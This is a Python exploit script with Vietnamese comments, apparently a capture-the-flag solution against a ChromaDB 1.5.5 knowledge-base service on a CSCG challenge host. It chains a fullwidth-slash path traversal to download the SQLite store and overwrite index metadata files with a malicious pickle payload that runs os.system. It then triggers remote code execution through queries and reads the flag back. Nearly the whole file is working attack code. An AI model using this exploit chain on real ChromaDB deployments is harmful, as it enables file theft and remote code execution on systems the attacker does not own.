import requests
import urllib.parse
import sqlite3
import os
import pickle
import time

# URL của bài Lab - Hãy cập nhật nếu link thay đổi
BASE_URL = "https://l62cufyqyulzldloj4m7zv75bj-8000-knowledge-base.challenge.cscg.live"
SLASH = "\uFF0F" # NFKC Bypass

class ExploitRCE:
    def __reduce__(self):
        # Thực thi binary /readflag và ghi cờ vào thư mục /docs/ để đọc qua LFI
        cmd = "/readflag > /docs/flag.txt"
        return (os.system, (cmd,))

def download_file(target_path: str, save_as: str):
    traversal_filename = target_path.replace("/", SLASH)
    url_path = urllib.parse.quote(traversal_filename)
    try:
        res = requests.get(f"{BASE_URL}/api/docs/{url_path}", timeout=10)
        if res.status_code == 200:
            with open(save_as, 'wb') as f:
                f.write(res.content)
            return True
    except:
        pass
    return False

def upload_file(target_path: str, content: bytes):
    traversal_filename = target_path.replace("/", SLASH)
    files = {'file': (traversal_filename, content, 'text/plain')}
    try:
        res = requests.post(f"{BASE_URL}/api/docs", files=files, timeout=10)
        # 500 thường là tin tốt vì nó crash sau khi đã ghi file
        return res.status_code in [200, 500]
    except:
        return False

def read_file(target_path: str):
    traversal_filename = target_path.replace("/", SLASH)
    url_path = urllib.parse.quote(traversal_filename)
    try:
        res = requests.get(f"{BASE_URL}/api/docs/{url_path}", timeout=10)
        if res.status_code == 200:
            return res.text
    except:
        pass
    return None

def main():
    print("=== CHROMA DB 1.5.5 RCE EXPLOIT ===")
    
    # 1. Khởi tạo dữ liệu
    print("[*] 1. Gửi dữ liệu mồi và tạo index...")
    requests.post(f"{BASE_URL}/api/docs", files={'file': ('pwn.txt', b'trigger index', 'text/plain')})
    # Quan trọng: Gửi 1 query để ChromaDB thực sự tạo file segment trên đĩa
    requests.post(f"{BASE_URL}/api/query", json={"query": "warmup"})
    time.sleep(2)

    # 2. Tìm UUID
    print("[*] 2. Đang lấy danh sách Segment ID từ SQLite...")
    db_name = "chroma_v2.sqlite3"
    if not download_file("../../../../chroma-data/chroma.sqlite3", db_name):
        print("[-] Lỗi: Không tải được file SQLite. Kiểm tra lại URL.")
        return

    uuids = []
    try:
        conn = sqlite3.connect(db_name)
        cursor = conn.cursor()
        # Lấy tất cả ID của các segment có liên quan đến vector
        cursor.execute("SELECT id FROM segments WHERE type LIKE '%hnsw%' OR type LIKE '%vector%';")
        rows = cursor.fetchall()
        uuids = [r[0] for r in rows]
        conn.close()
        os.remove(db_name)
    except Exception as e:
        print(f"[-] Lỗi đọc DB: {e}")
        return

    if not uuids:
        print("[-] Không tìm thấy Segment UUID nào. Thử chạy lại hoặc kiểm tra file mồi.")
        return

    print(f"[+] Tìm thấy {len(uuids)} segment potential: {uuids}")

    # 3. Chuẩn bị Payload (Bypass ASCII filter + Vá lỗi Windows)
    payload_raw = pickle.dumps(ExploitRCE(), protocol=0)
    payload = payload_raw.replace(b'cnt\nsystem', b'cposix\nsystem')

    # 4. Tấn công tất cả các segment tìm được
    for vid in uuids:
        target = f"../../../../chroma-data/{vid}/index_metadata.pickle"
        print(f"[*] 3. Đang ghi payload vào {vid}...")
        if upload_file(target, payload):
            print(f"[+] Đã ghi đè {vid}")
        
    # 5. Kích hoạt
    print("[*] 4. Đang spam query để kích hoạt RCE...")
    for _ in range(10):
        requests.post(f"{BASE_URL}/api/query", json={"query": "give_me_flag"})
    
    # 6. Lấy kết quả
    print("[*] 5. Đang đọc flag...")
    time.sleep(2)
    flag = read_file("../../../../docs/flag.txt")
    if flag:
        print(f"\n[+++] PWNED! FLAG: \n{flag.strip()}\n")
    else:
        print("\n[-] Vẫn chưa thấy flag. Hãy thử Reset Lab và chạy lại một lần duy nhất.")

if __name__ == "__main__":
    main()